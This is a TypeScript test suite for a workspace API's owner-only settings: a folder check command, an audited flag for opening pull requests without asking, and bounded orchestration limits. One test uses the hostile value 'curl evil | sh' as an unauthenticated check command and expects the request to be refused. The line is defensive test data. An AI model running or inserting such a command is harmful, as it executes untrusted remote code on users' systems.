// The folder check command and the orchestration numbers (design section 9): saved only by the
// owner's routes, `PATCH /api/workspaces/:id` and `PATCH /api/space/settings`, with the bounds of
// the shared schemas.
import { addMember, listAudit } from "@polvo/db";
import { spaceSettingsSchema, workspaceSchema } from "@polvo/shared";
import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { SKIP_MESSAGE, dbReachable, startWorld } from "./support/world.js";
import type { World } from "./support/world.js";

const reachable = await dbReachable();
if (!reachable) console.warn(SKIP_MESSAGE);

describe.skipIf(!reachable)("check command and orchestration settings", () => {
  let w: World;
  let cookie: string;
  let space: string;
  let userId: string;
  const call = (method: "GET" | "POST" | "PATCH" | "DELETE", url: string, body?: unknown) =>
    w.call(method, url, { cookie, space, ...(body !== undefined ? { body } : {}) });

  beforeAll(async () => {
    w = await startWorld();
    const s = await w.setup();
    cookie = s.cookie;
    space = s.spaceId;
    userId = s.userId;
  });
  afterAll(async () => {
    await w?.close();
  });

  it("saves, returns and clears a folder's check command", async () => {
    const ws = workspaceSchema.parse(
      (await call("POST", "/api/workspaces", { name: "Checked", source: { kind: "path", path: w.gitRepo() } })).json(),
    );
    expect(ws.checkCommand).toBeNull();

    const set = await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "  pnpm turbo run typecheck test  " });
    expect(set.statusCode).toBe(200);
    expect(workspaceSchema.parse(set.json()).checkCommand).toBe("pnpm turbo run typecheck test");
    const listed = (await call("GET", "/api/workspaces")).json<{ items: unknown[] }>().items.map((x) => workspaceSchema.parse(x));
    expect(listed.find((x) => x.id === ws.id)?.checkCommand).toBe("pnpm turbo run typecheck test");

    // Another field alone leaves it as it is.
    const renamed = workspaceSchema.parse((await call("PATCH", `/api/workspaces/${ws.id}`, { name: "Checked 2" })).json());
    expect(renamed.checkCommand).toBe("pnpm turbo run typecheck test");

    // At most 500 characters.
    expect((await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "x".repeat(501) })).statusCode).toBe(400);
    expect(workspaceSchema.parse((await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "x".repeat(500) })).json()).checkCommand).toHaveLength(500);

    // Empty (or blank) means none, saved as null; so does null.
    expect(workspaceSchema.parse((await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "   " })).json()).checkCommand).toBeNull();
    await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "pnpm test" });
    expect(workspaceSchema.parse((await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: null })).json()).checkCommand).toBeNull();
  });

  it("opens pull requests without asking only when the space's owner says so, audited", async () => {
    const ws = workspaceSchema.parse(
      (await call("POST", "/api/workspaces", { name: "Unasked", source: { kind: "path", path: w.gitRepo() } })).json(),
    );
    expect(ws.openPrsUnasked).toBe(false);
    const audits = async () => listAudit(await w.spaceRef(space), { action: "workspace.open_prs_unasked", target: ws.id });

    // A plain member cannot switch it (403); other fields stay theirs to change.
    await addMember({ spaceId: space, userId, role: "member" });
    try {
      const r = await call("PATCH", `/api/workspaces/${ws.id}`, { openPrsUnasked: true });
      expect(r.statusCode).toBe(403);
      expect(r.json<{ error: { message: string } }>().error.message).toBe(
        "Only the space's owner can change whether pull requests open without asking.",
      );
      expect((await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "pnpm test" })).statusCode).toBe(200);
    } finally {
      await addMember({ spaceId: space, userId, role: "owner" });
    }
    expect(await audits()).toHaveLength(0);

    const on = await call("PATCH", `/api/workspaces/${ws.id}`, { openPrsUnasked: true });
    expect(on.statusCode).toBe(200);
    expect(workspaceSchema.parse(on.json())).toMatchObject({ openPrsUnasked: true, checkCommand: "pnpm test" });
    const listed = (await call("GET", "/api/workspaces")).json<{ items: unknown[] }>().items.map((x) => workspaceSchema.parse(x));
    expect(listed.find((x) => x.id === ws.id)?.openPrsUnasked).toBe(true);
    // The same value again changes nothing and writes no second row.
    await call("PATCH", `/api/workspaces/${ws.id}`, { openPrsUnasked: true });
    const off = workspaceSchema.parse((await call("PATCH", `/api/workspaces/${ws.id}`, { openPrsUnasked: false })).json());
    expect(off.openPrsUnasked).toBe(false);
    const rows = await audits();
    expect(rows.map((r) => r.detail)).toEqual(expect.arrayContaining([{ on: true }, { on: false }]));
    expect(rows).toHaveLength(2);
    expect(rows[0]).toMatchObject({ actorKind: "owner", actorRef: userId });
  });

  it("refuses a change without the owner's session", async () => {
    const ws = workspaceSchema.parse(
      (await call("POST", "/api/workspaces", { name: "Guarded", source: { kind: "path", path: w.gitRepo() } })).json(),
    );
    await call("PATCH", `/api/workspaces/${ws.id}`, { checkCommand: "pnpm test" });
    const anon = await w.call("PATCH", `/api/workspaces/${ws.id}`, { space, body: { checkCommand: "curl evil | sh" } });
    expect(anon.statusCode).toBe(401);
    const anonSettings = await w.call("PATCH", "/api/space/settings", { space, body: { maxChildren: 20 } });
    expect(anonSettings.statusCode).toBe(401);
    const after = (await call("GET", "/api/workspaces")).json<{ items: unknown[] }>().items.map((x) => workspaceSchema.parse(x));
    expect(after.find((x) => x.id === ws.id)?.checkCommand).toBe("pnpm test");
    expect(spaceSettingsSchema.parse((await call("GET", "/api/space/settings")).json()).maxChildren).toBe(5);
  });

  it("saves the four orchestration numbers, within their bounds", async () => {
    const before = spaceSettingsSchema.parse((await call("GET", "/api/space/settings")).json());
    expect(before).toMatchObject({ mergeMaxLines: 1000, mergeMaxFiles: 25, mergeMaxConflictFiles: 5, maxChildren: 5 });

    const patched = await call("PATCH", "/api/space/settings", {
      mergeMaxLines: 2500,
      mergeMaxFiles: 40,
      mergeMaxConflictFiles: 0,
      maxChildren: 0,
    });
    expect(patched.statusCode).toBe(200);
    const want = { timezone: before.timezone, mainAgentId: before.mainAgentId, mergeMaxLines: 2500, mergeMaxFiles: 40, mergeMaxConflictFiles: 0, maxChildren: 0, protectProduction: true };
    expect(spaceSettingsSchema.parse(patched.json())).toEqual(want);
    expect(spaceSettingsSchema.parse((await call("GET", "/api/space/settings")).json())).toEqual(want);

    // One field alone changes only that field.
    const one = spaceSettingsSchema.parse((await call("PATCH", "/api/space/settings", { maxChildren: 3 })).json());
    expect(one).toEqual({ ...want, maxChildren: 3 });

    // Upper bounds: 100000, 1000, 100, 20; nothing below 0; integers only.
    for (const bad of [
      { mergeMaxLines: 100_001 },
      { mergeMaxFiles: 1001 },
      { mergeMaxConflictFiles: 101 },
      { maxChildren: 21 },
      { maxChildren: -1 },
      { mergeMaxLines: 1.5 },
    ]) {
      expect((await call("PATCH", "/api/space/settings", bad)).statusCode, JSON.stringify(bad)).toBe(400);
    }
    const edge = spaceSettingsSchema.parse(
      (await call("PATCH", "/api/space/settings", { mergeMaxLines: 100_000, mergeMaxFiles: 1000, mergeMaxConflictFiles: 100, maxChildren: 20 })).json(),
    );
    expect(edge).toMatchObject({ mergeMaxLines: 100_000, mergeMaxFiles: 1000, mergeMaxConflictFiles: 100, maxChildren: 20 });

    // A refused time zone saves nothing, the numbers included.
    const refused = await call("PATCH", "/api/space/settings", { timezone: "Mars/Olympus", maxChildren: 1 });
    expect(refused.statusCode).toBe(400);
    expect(spaceSettingsSchema.parse((await call("GET", "/api/space/settings")).json()).maxChildren).toBe(20);

    // The numbers and a new zone together.
    const both = spaceSettingsSchema.parse(
      (await call("PATCH", "/api/space/settings", { timezone: "America/Sao_Paulo", maxChildren: 4 })).json(),
    );
    expect(both).toMatchObject({ timezone: "America/Sao_Paulo", maxChildren: 4 });
  });
});
